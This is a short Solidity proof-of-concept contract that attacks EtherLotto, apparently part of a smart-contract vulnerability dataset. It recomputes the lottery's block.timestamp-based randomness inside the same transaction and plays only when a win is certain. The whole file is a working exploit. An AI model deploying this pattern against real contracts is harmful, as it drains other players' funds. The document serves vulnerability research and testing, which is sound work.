pragma solidity ^0.4.24;

import "../dataset/time_manipulation/ether_lotto.sol";

// Proof-of-concept attacker for the time_manipulation vulnerability in EtherLotto.
// Because the "random" winner selection is derived purely from block.timestamp,
// an attacker can recompute the exact same value inside the SAME transaction and
// only ever participate when it is guaranteed to win the accumulated pot.
contract EtherLottoAttack {

    EtherLotto public lotto;

    function EtherLottoAttack(address _lotto) public {
        lotto = EtherLotto(_lotto);
    }

    // Must receive the jackpot payout.
    function () public payable {}

    // Reproduces the contract's own randomness from the predictable timestamp
    // and only plays when the outcome is a guaranteed win.
    function attack() public payable {
        require(msg.value == 10);

        // Same formula as EtherLotto.play(): uint(sha3(block.timestamp)) % 2
        uint random = uint(keccak256(abi.encodePacked(block.timestamp))) % 2;

        // Only ever play when we are guaranteed to win.
        require(random == 0);

        lotto.play.value(10)();
    }

    function balance() public view returns (uint) {
        return address(this).balance;
    }
}
